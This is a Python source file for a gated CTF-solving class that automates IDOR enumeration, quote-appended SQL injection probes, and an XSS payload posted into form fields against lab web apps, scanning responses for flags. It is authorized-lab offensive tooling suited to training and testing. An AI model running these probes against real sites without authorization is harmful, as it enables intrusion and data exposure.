"""CTFSolver — authorized flag capture on labs, then learn from it.

Runs a set of generic techniques (the ones that solved Hacker101 Micro-CMS:
path object access / IDOR, path SQLi, POST-body XSS/SSTI, GET-param injection),
scans every response for flags, and returns a CTFResult. Gated by ctf.compliance
(engagement_type='ctf' + lab host / attestation). Optionally seals an evidence
pair per flag and feeds solved techniques into the learning loop.
"""
from __future__ import annotations

from dataclasses import dataclass, field
from urllib.parse import urljoin, urlencode

from engines.evidence import HTTPRequest, HTTPResponse, DirectHTTPTransport, EvidenceEngine
from ctf.flag import extract_flags
from ctf.compliance import ctf_gate
from ctf.model import Flag, CTFResult


@dataclass
class CTFConfig:
    id_templates: tuple = ("page/{id}", "page/edit/{id}")
    create_paths: tuple = ("page/create",)
    id_range: range = field(default_factory=lambda: range(1, 16))
    post_fields: tuple = ("title", "body", "content")
    xss_body: str = '<img src=x onerror=alert(1)>'
    platform: str | None = None


class CTFSolver:
    def __init__(self, engagement, base_url: str, transport=None,
                 config: CTFConfig | None = None, evidence_engine: EvidenceEngine | None = None):
        self.engagement = engagement
        self.base_url = base_url if base_url.endswith("/") else base_url + "/"
        self.transport = transport or DirectHTTPTransport()
        self.cfg = config or CTFConfig()
        self.engine = evidence_engine

    # -- http helpers -----------------------------------------------------

    def _url(self, path: str) -> str:
        return urljoin(self.base_url, path)

    def _send(self, req: HTTPRequest) -> HTTPResponse | None:
        try:
            return self.transport.send(req)
        except Exception:
            return None

    def _get(self, path: str) -> tuple[HTTPRequest, HTTPResponse | None]:
        req = HTTPRequest("GET", self._url(path), {"User-Agent": "omnitrix-ctf/1.0"})
        return req, self._send(req)

    def _post(self, path: str, data: dict) -> tuple[HTTPRequest, HTTPResponse | None]:
        req = HTTPRequest("POST", self._url(path),
                          {"Content-Type": "application/x-www-form-urlencoded",
                           "User-Agent": "omnitrix-ctf/1.0"}, body=urlencode(data))
        return req, self._send(req)

    def _flags_in(self, resp: HTTPResponse | None) -> list[str]:
        if resp is None:
            return []
        return extract_flags(resp.body or "", self.cfg.platform)

    def _seal(self, req, resp, vuln_class):
        if self.engine is None or resp is None:
            return
        try:
            import uuid
            self.engine.capture_from_pair(
                req, resp, finding_id=uuid.uuid4().hex[:12],
                engagement_id=self.engagement.engagement_id, source="ctf-solver")
        except Exception:
            pass

    # -- techniques -------------------------------------------------------

    def technique_path_object_access(self) -> list[Flag]:
        """IDOR: walk ids over each template; any flag in any response is a win
        (covers the '/page/N is 403 but /page/edit/N leaks it' pattern)."""
        out = []
        for i in self.cfg.id_range:
            for tmpl in self.cfg.id_templates:
                path = tmpl.format(id=i)
                req, resp = self._get(path)
                for val in self._flags_in(resp):
                    out.append(Flag(val, "path-idor", "idor", self._url(path)))
                    self._seal(req, resp, "idor")
        return out

    def technique_path_sqli(self) -> list[Flag]:
        out = []
        for i in self.cfg.id_range:
            for tmpl in self.cfg.id_templates:
                path = tmpl.format(id=i) + "%27"          # append a quote
                req, resp = self._get(path)
                for val in self._flags_in(resp):
                    out.append(Flag(val, "path-sqli", "sqli", self._url(path)))
                    self._seal(req, resp, "sqli")
        return out

    def technique_post_body_injection(self) -> list[Flag]:
        out = []
        for create in self.cfg.create_paths:
            data = {f: self.cfg.xss_body for f in self.cfg.post_fields}
            req, resp = self._post(create, data)
            # flag may land on the created page (body sink)
            for val in self._flags_in(resp):
                out.append(Flag(val, "post-body-xss", "xss",
                                resp.headers.get("Location", self._url(create)) if resp else ""))
                self._seal(req, resp, "xss")
            # ...or on the index listing (title sink, unescaped)
            ireq, iresp = self._get("")
            for val in self._flags_in(iresp):
                out.append(Flag(val, "title-xss", "xss", self.base_url))
                self._seal(ireq, iresp, "xss")
        return out

    # -- orchestration ----------------------------------------------------

    def solve(self, learn_store=None) -> CTFResult:
        gate = ctf_gate(self.engagement, self.base_url)
        if not gate:
            raise PermissionError("CTF mode blocked: " + "; ".join(gate.reasons))

        result = CTFResult(target=self.base_url)
        techniques = [
            ("path-idor", self.technique_path_object_access),
            ("path-sqli", self.technique_path_sqli),
            ("post-body", self.technique_post_body_injection),
        ]
        seen: set[str] = set()
        for name, fn in techniques:
            result.techniques_tried.append(name)
            try:
                for flag in fn():
                    if flag.value not in seen:
                        seen.add(flag.value)
                        result.flags.append(flag)
            except Exception as e:
                result.notes.append(f"{name} errored: {e}")

        if learn_store is not None and result.flags:
            from ctf.learn import learn_from_result
            learn_from_result(learn_store, result)
        return result
